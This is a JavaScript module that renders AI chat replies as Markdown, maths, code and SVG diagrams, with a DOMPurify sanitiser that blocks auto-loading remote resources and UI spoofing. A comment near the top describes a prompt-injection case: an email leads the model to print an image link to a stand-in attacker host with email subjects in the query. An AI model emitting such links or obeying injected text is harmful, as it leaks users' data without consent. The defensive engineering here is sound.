// Markdown + LaTeX + code highlighting for model replies. All bundled locally (works offline).
import { Marked } from 'marked';
import markedKatex from 'marked-katex-extension';
import { markedHighlight } from 'marked-highlight';
import DOMPurify from 'dompurify';
import hljs from 'highlight.js/lib/core';
import javascript from 'highlight.js/lib/languages/javascript';
import typescript from 'highlight.js/lib/languages/typescript';
import python from 'highlight.js/lib/languages/python';
import rust from 'highlight.js/lib/languages/rust';
import json from 'highlight.js/lib/languages/json';
import bash from 'highlight.js/lib/languages/bash';
import powershell from 'highlight.js/lib/languages/powershell';
import css from 'highlight.js/lib/languages/css';
import xml from 'highlight.js/lib/languages/xml';
import sql from 'highlight.js/lib/languages/sql';
import cpp from 'highlight.js/lib/languages/cpp';
import java from 'highlight.js/lib/languages/java';
import yaml from 'highlight.js/lib/languages/yaml';
import markdown from 'highlight.js/lib/languages/markdown';
import 'katex/dist/katex.min.css';

// A reply is drawn the moment it arrives, so anything in it that loads by itself (an image, a video poster, a background, a style)
// would send a request with no tool call and no approval: a mail could ask for ![](https://attacker/?q=<subjects>) and the model
// might print it. This sanitiser (its own instance, so other users of DOMPurify are untouched) keeps only data: and blob: sources;
// links stay links, since following one is the person's own click.
const purify = DOMPurify(window);
const LOCAL_SRC = /^\s*(data:|blob:)/i;
const URL_ATTRS = ['fill', 'stroke', 'filter', 'clip-path', 'mask', 'marker-start', 'marker-mid', 'marker-end', 'cursor'];
const OUTSIDE_URL = /url\s*\(\s*['"]?\s*(?!#)/i;
const SRC_ATTRS = ['src', 'srcset', 'poster', 'background', 'lowsrc', 'dynsrc', 'data', 'codebase', 'action', 'formaction'];
// A reply must not be able to look like the app or work as a part of it: a sheet that asks for the PIN, an approval card, a button the app
// listens to. The app's own markup in a reply (the code box, maths, highlighting, the box of a task list) carries a mark made anew each time the
// app starts, which nothing the model writes can know. Without it: no form controls, no class, id or data attributes, and only styles that
// colour, size or space the text. The mark itself never reaches the page.
const MARK = crypto.getRandomValues(new Uint32Array(4)).join('-');
const own = (html) => html.replace(/<([a-zA-Z][\w-]*)/g, `<$1 data-own="${MARK}"`);
const isOwn = (node) => node.getAttribute?.('data-own') === MARK;
const CONTROLS = ['button', 'input', 'select', 'textarea', 'form', 'fieldset', 'legend', 'label', 'option', 'optgroup', 'datalist', 'output', 'meter', 'progress', 'dialog', 'menu', 'template', 'slot'];
const NAMES = /^(class|id|name|for|form|data-.*|popover.*|command.*|tabindex|accesskey|autofocus|contenteditable|draggable|slot|part|is)$/i;
const STYLES = /^(color|background(-color)?|opacity|font(-.*)?|line-height|letter-spacing|word-spacing|text-(align|decoration|transform|indent|anchor|wrap|overflow)(-.*)?|white-space(-collapse)?|vertical-align|display|(min-|max-)?(width|height)|padding(-.*)?|margin(-.*)?|border(-.*)?|list-style(-type|-position)?|gap|row-gap|column-gap|flex(-.*)?|align-.*|justify-.*|grid-template-columns|direction|unicode-bidi|word-break|overflow-wrap|fill(-.*)?|stroke(-.*)?|stop-.*|dominant-baseline|paint-order)$/;
const DRAWN = new Set(['c-teal', 'c-amber', 'c-coral', 't', 'th', 'ts', 'axis', 'guide']); // the classes a diagram may use (diagram.css, config/server/prompts/ui.md)
let diagram = false; // a diagram needs the ids inside it; diagramHtml gives them names of its own
purify.addHook('uponSanitizeElement', (node, data) => { if (CONTROLS.includes(data.tagName)) data.allowedTags[data.tagName] = isOwn(node); });
purify.addHook('afterSanitizeAttributes', (node) => {
  if (isOwn(node)) node.removeAttribute('data-own');
  else for (const a of [...(node.attributes ?? [])]) if (NAMES.test(a.name) && !(diagram && (a.name === 'id' || (a.name === 'class' && a.value.trim().split(/\s+/).every((c) => DRAWN.has(c)))))) node.removeAttribute(a.name);
  if (node.style && !node.closest?.('.katex')) {
    const bad = [...node.style].filter((p) => !STYLES.test(p) || (p.startsWith('margin') && !/^(auto|\+?[\d.]+[a-z%]*)$/i.test(node.style.getPropertyValue(p))));
    // what tries to leave its place loses all of its style, its size too; anything else only what is not on the list
    if (bad.some((p) => /^(position|top|left|right|bottom|inset|margin|transform|translate|scale|rotate|zoom|float|offset)/.test(p) && !/^(static|relative|none|normal|auto|1|0px)$/.test(node.style.getPropertyValue(p)))) node.removeAttribute('style');
    else for (const p of bad) node.style.removeProperty(p);
  }
  if (node.getAttribute?.('style') === '') node.removeAttribute('style');
  for (const a of SRC_ATTRS) { const v = node.getAttribute?.(a); if (v != null && (a === 'srcset' || !LOCAL_SRC.test(v))) node.removeAttribute(a); }
  node.removeAttribute?.('ping');
  if (node.nodeName === 'OL' && (node.start || 1) + node.childElementCount > 100) node.classList.add('long'); // room for its numbers (chat.css)
  // SVG pulls in other documents with href on image, use and feImage; only same-document references (#id) stay
  if (/^(image|use|feimage)$/i.test(node.nodeName)) for (const a of ['href', 'xlink:href']) { const v = node.getAttribute(a); if (v != null && !/^\s*#/.test(v)) node.removeAttribute(a); }
  for (const a of URL_ATTRS) { const v = node.getAttribute?.(a); if (v != null && (OUTSIDE_URL.test(v) || v.includes('\\'))) node.removeAttribute(a); } // fill="url(https://...)" and the like: only url(#id) stays; a CSS escape could spell url
  // A style keeps only colour and length functions; anything else with a ( (url, image-set, any image function) or a CSS escape (\75 rl)
  // could load something, so the whole attribute goes (R1-2)
  const style = node.getAttribute?.('style');
  if (style) {
    let rest = style;
    for (let i = 0; i < 3; i++) rest = rest.replace(/\b(?:rgba?|hsla?|calc|var|min|max|clamp)\(\s*[-\w.,%\s#+*/]*\)/gi, '');
    if (/[(\\]/.test(rest)) node.removeAttribute('style');
    // nothing in a reply leaves its place: it could lie over the messages and the buttons (KaTeX sets negative margins itself)
    if (/position\s*:\s*(fixed|absolute|sticky)/i.test(style) || (/margin[\w-]*\s*:[^;]*-\s*[\d.]/i.test(style) && !node.closest('.katex'))) node.removeAttribute('style');
  }
});
const PURIFY = { ADD_ATTR: ['target'], FORBID_TAGS: ['style', 'link', 'meta', 'base'] };
// A diagram the model drew: the SVG profile, and nothing that runs, restyles the page or reaches another document (on* attributes are
// removed by DOMPurify itself; external hrefs and url() by the hook above).
const DIAGRAM = { USE_PROFILES: { svg: true, svgFilters: true }, FORBID_TAGS: ['script', 'style', 'foreignObject', 'animate', 'animateMotion', 'animateTransform', 'set', 'link', 'meta', 'base'] };

Object.entries({
  javascript, typescript, python, rust, json, bash, powershell, css, xml, sql, cpp, java, yaml, markdown,
}).forEach(([name, lang]) => hljs.registerLanguage(name, lang));
hljs.registerAliases(['js'], { languageName: 'javascript' });
hljs.registerAliases(['ts'], { languageName: 'typescript' });
hljs.registerAliases(['py'], { languageName: 'python' });
hljs.registerAliases(['rs'], { languageName: 'rust' });
hljs.registerAliases(['sh', 'shell', 'zsh'], { languageName: 'bash' });
hljs.registerAliases(['ps1'], { languageName: 'powershell' });
hljs.registerAliases(['html'], { languageName: 'xml' });
hljs.registerAliases(['c', 'h', 'hpp'], { languageName: 'cpp' });
hljs.registerAliases(['yml'], { languageName: 'yaml' });
hljs.registerAliases(['md'], { languageName: 'markdown' });

const escapeHtml = (t) => t.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

// Highlighted HTML for a code string (used by code blocks and the artifact source view).
export function highlightCode(code, lang) {
  return hljs.getLanguage(lang) ? hljs.highlight(code, { language: lang }).value : hljs.highlightAuto(code).value;
}

// The language and the Copy button of a code box (`lang` already escaped). The desktop draws them small in the top right corner with the
// icon (hydrateIcons fills it; the word is hidden); the phone, which does not fill it, keeps its own 44 pt bar with the word.
export const codeHead = (lang) => `<div class="code-head"><span class="code-lang" data-lang="${lang}">${lang || 'code'}</span><button type="button" class="copy-btn" title="Copy code"><span data-icon="copy" data-size="16" aria-hidden="true"></span><span class="copy-word">Copy</span></button></div>`;

const ownMaths = (ext) => ({ ...ext, extensions: ext.extensions.map((x) => ({ ...x, renderer(t) { return own(x.renderer.call(this, t)); } })) });
const marked = new Marked(
  markedHighlight({
    emptyLangClass: 'hljs',
    langPrefix: 'hljs language-',
    highlight: highlightCode,
  }),
  ownMaths(markedKatex({ throwOnError: false, nonStandard: true })),
  {
    gfm: true,
    breaks: false,
    // Highlighting already ran, so `text` is HTML.
    renderer: {
      code({ text, lang }) {
        const name = escapeHtml((lang || '').split(/\s/)[0]);
        return own(`<div class="code-box">${codeHead(name)}<pre><code class="hljs language-${name}">${text}</code></pre></div>`);
      },
      checkbox: ({ checked }) => own(`<input type="checkbox" disabled${checked ? ' checked' : ''}> `),
    },
  },
);

// Models often write math as \( ... \) and \[ ... \]; convert to $ / $$ outside code. Code is fenced with ``` or ~~~, in backticks, or
// indented by four after a blank line (not under a list item, where four spaces are the item's own text and may be maths).
const CODE_SPANS = /(```[\s\S]*?(?:```|$)|(?<=^|\n)[ \t]{0,3}~~~[\s\S]*?(?:\n[ \t]{0,3}~~~|$)|(?<=^\n*|(?:^|\n)(?![ \t]|[-*+] |\d+[.)] )[^\n]+\n[ \t]*\n)(?: {4}|\t)[^\n]*(?:\n(?:(?: {4}|\t)[^\n]*|[ \t]*(?=\n)))*|`[^`\n]*`)/g;
function normaliseMath(text) {
  return text
    .split(CODE_SPANS)
    .map((part, i) => (i % 2 ? part : part
      .replace(/\\\[([\s\S]+?)\\\]/g, (_, m) => `\n$$${m}$$\n`)
      .replace(/\\\(([\s\S]+?)\\\)/g, (_, m) => `$${m}$`)))
    .join('');
}

// ---- diagrams ---------------------------------------------------------------------------------------------------------------
// A fenced block tagged "svg" is drawn as a diagram. While it streams it is only a placeholder: the SVG is drawn once its closing fence
// has arrived, never half written. What the model sends is untrusted: it must parse as XML, is sanitised, and is put in the page as inline
// SVG (no iframe, no eval) scaled to the bubble's width from its viewBox. Anything that fails shows the code with a small note.
const isSvgFence = (t) => t.type === 'code' && /^svg$/i.test((t.lang ?? '').split(/\s/)[0]);
function fenceClosed(raw) {
  const lines = raw.replace(/\s+$/, '').split('\n');
  const open = /^ {0,3}(`{3,}|~{3,})/.exec(lines[0]);
  const close = lines.length > 1 && /^ {0,3}(`{3,}|~{3,})\s*$/.exec(lines.at(-1));
  return !!open && !!close && close[1][0] === open[1][0] && close[1].length >= open[1].length;
}
// While a diagram is being written: a skeleton of one (boxes joined by lines) with the rolling highlight of skeleton.css, not code.
const PENDING_DIAGRAM = '<div class="diagram-pending" role="status" aria-label="Drawing a diagram"><span class="dp-row"><i class="dp-box"></i><i class="dp-link"></i><i class="dp-box"></i><i class="dp-link"></i><i class="dp-box"></i></span><span class="dp-cap">Drawing a diagram</span></div>';
const DIAGRAM_FAILED = '<p class="diagram-note">diagram failed to render</p>';
let diagrams = 0;
function diagramHtml(source) {
  try {
    const doc = new DOMParser().parseFromString(source, 'image/svg+xml');
    if (doc.querySelector('parsererror') || doc.documentElement.localName !== 'svg') return null;
    const tpl = document.createElement('template');
    diagram = true;
    try { tpl.innerHTML = purify.sanitize(source, DIAGRAM); } finally { diagram = false; }
    const svg = tpl.content.querySelector('svg');
    if (!svg) return null;
    for (const e of svg.querySelectorAll('*')) { // a diagram carries no links at all: only references inside the document (#id) stay
      for (const n of ['href', 'xlink:href']) if (e.hasAttribute(n) && !/^\s*#/.test(e.getAttribute(n))) e.removeAttribute(n);
      e.removeAttribute('target');
    }
    // the names inside it get a start of their own, so none of them is the name of something in the app
    const mine = new Map([...svg.querySelectorAll('[id]'), ...(svg.id ? [svg] : [])].map((e, i) => [e.id, `dg${++diagrams}-${i}`]));
    for (const e of [svg, ...svg.querySelectorAll('*')]) for (const a of [...e.attributes]) {
      if (a.name === 'id') e.id = mine.get(a.value) ?? '';
      else if (a.value.includes('#')) e.setAttribute(a.name, a.value.replace(/^(\s*)#([^\s)"']+)$|(url\(\s*["']?)#([^\s)"']+)/gi, (all, s, whole, u, inner) => (mine.has(whole ?? inner) ? `${s ?? u}#${mine.get(whole ?? inner)}` : all)));
    }
    let box = svg.getAttribute('viewBox');
    if (!box) { // no viewBox: made from a plain width and height, else it cannot be scaled
      const w = parseFloat(svg.getAttribute('width')), h = parseFloat(svg.getAttribute('height'));
      if (!(w > 0 && h > 0)) return null;
      box = `0 0 ${w} ${h}`;
      svg.setAttribute('viewBox', box);
    }
    const n = box.trim().split(/[\s,]+/).map(Number);
    if (n.length !== 4 || n.some((x) => !Number.isFinite(x)) || !(n[2] > 0 && n[3] > 0)) return null;
    svg.setAttribute('width', '100%');
    svg.removeAttribute('height');
    const label = svg.querySelector('title')?.textContent.trim().slice(0, 120) || 'Diagram';
    return `<figure class="diagram" role="img" aria-label="${escapeHtml(label)}">${svg.outerHTML}</figure>`;
  } catch { return null; }
}
function plainBlock(t) {
  const one = [t];
  if (marked.defaults.walkTokens) marked.walkTokens(one, marked.defaults.walkTokens); // the code highlighter hooks in here
  return purify.sanitize(marked.parser(one), PURIFY);
}

// A reply is drawn again on every paint while it streams, but all of it except the last block is the same as
// the paint before. So it is rendered block by block (a block is a paragraph, a list, a code fence, a table...)
// and each block's finished, sanitised HTML is remembered: only the block still being written is worked out again.
const blocks = new Map();
const BLOCK_CACHE = 600;
// The same, as a list: one entry per block, so a caller can tell which blocks did not change (chat-ui.js).
// done: nothing more is coming, so a diagram without its end is shown as it is instead of as being drawn.
export function renderBlocks(text, { done = false } = {}) {
  const tokens = marked.lexer(normaliseMath(text));
  const list = [];
  // One diagram per reply: a model that second-guesses itself writes another one after the first, and the later one is the one it settled on.
  const lastSvg = tokens.findLastIndex(isSvgFence);
  for (const [i, t] of tokens.entries()) {
    if (t.type === 'space' || (t.type === 'code' && !t.text.trim())) continue; // a fence with nothing in it is no box
    if (isSvgFence(t) && i !== lastSvg) continue;
    if (isSvgFence(t) && !fenceClosed(t.raw) && !done) { list.push(PENDING_DIAGRAM); continue; } // still being written: not cached, not drawn
    // Guessing the language of a fence with none costs several times a highlight, on every paint: not until the fence is closed.
    const guessing = !done && t.type === 'code' && !t.lang && /^ {0,3}(`{3}|~{3})/.test(t.raw) && !fenceClosed(t.raw);
    const key = `${t.type}\u0000${guessing ? 'open\u0000' : ''}${t.raw}`;
    let part = blocks.get(key);
    if (part === undefined) {
      part = isSvgFence(t) ? (diagramHtml(t.text) ?? `${plainBlock(t)}${DIAGRAM_FAILED}`)
        : guessing ? purify.sanitize(own(`<div class="code-box">${codeHead('')}<pre><code class="hljs language-">${escapeHtml(t.text)}</code></pre></div>`), PURIFY)
          : plainBlock(t);
      // never less room than the reply in hand needs, or a long one would be worked out again from the top on every paint
      while (blocks.size >= Math.max(BLOCK_CACHE, tokens.length * 2)) blocks.delete(blocks.keys().next().value);
    } else blocks.delete(key); // last used goes last: what is let go first is what was not asked for the longest
    blocks.set(key, part);
    list.push(part);
  }
  return list;
}
export const renderMarkdown = (text) => renderBlocks(text).join('');
